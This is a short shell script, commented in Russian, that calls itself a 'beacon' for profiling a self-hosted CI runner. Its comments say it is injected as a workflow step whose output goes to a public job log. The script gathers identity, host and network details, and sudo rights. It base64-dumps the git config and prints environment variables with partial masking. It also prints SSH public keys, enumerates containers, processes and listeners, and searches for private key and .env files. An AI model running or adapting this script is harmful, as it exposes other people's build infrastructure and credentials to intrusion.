#!/bin/sh
# beacon: портрет self-hosted раннера. Вставляется шагом, continue-on-error: true.
# Всё, что печатается, попадает в публичный лог job (public repo).
m(){ echo "=====BCN:$1====="; }
m id; id; echo "whoami=$(whoami) home=$HOME"
m host; hostname; uname -a; cat /etc/os-release 2>/dev/null | head -5
m net; (ip -br a 2>/dev/null || ifconfig 2>/dev/null) | head -20
curl -s -m 8 https://ipinfo.io/json; echo
m sudo; sudo -n -l 2>&1 | head -25
m gitcfg_b64; base64 -w0 "$HOME/.gitconfig" 2>/dev/null; echo
m env; env | sort | sed -E 's/(TOKEN|PAT|KEY|PASS|SECRET|PRIVATE)[A-Z_]*=.*/\1…=<redacted>/'
m ssh; ls -la "$HOME/.ssh" 2>/dev/null; for f in "$HOME"/.ssh/*.pub; do [ -f "$f" ] && cat "$f"; done
m docker; docker ps --format '{{.Names}} {{.Image}} {{.Ports}}' 2>&1 | head -20
m work; ls -la "$HOME"/_work "$HOME"/actions-runner "$HOME"/.cache 2>/dev/null | head -40
m mounts; mount | grep -vE 'proc|sys|dev/pts|cgroup' | head -25
m ps; ps -eo user,pid,etime,args --sort=-etime 2>/dev/null | head -30
m pem; find "$HOME" /etc /opt -maxdepth 4 \( -name '*.pem' -o -name '*.key' -o -name 'id_*' -o -name '.env' \) 2>/dev/null | head -30
m listeners; (ss -lntp 2>/dev/null || netstat -lntp 2>/dev/null) | head -20
m done
exit 0
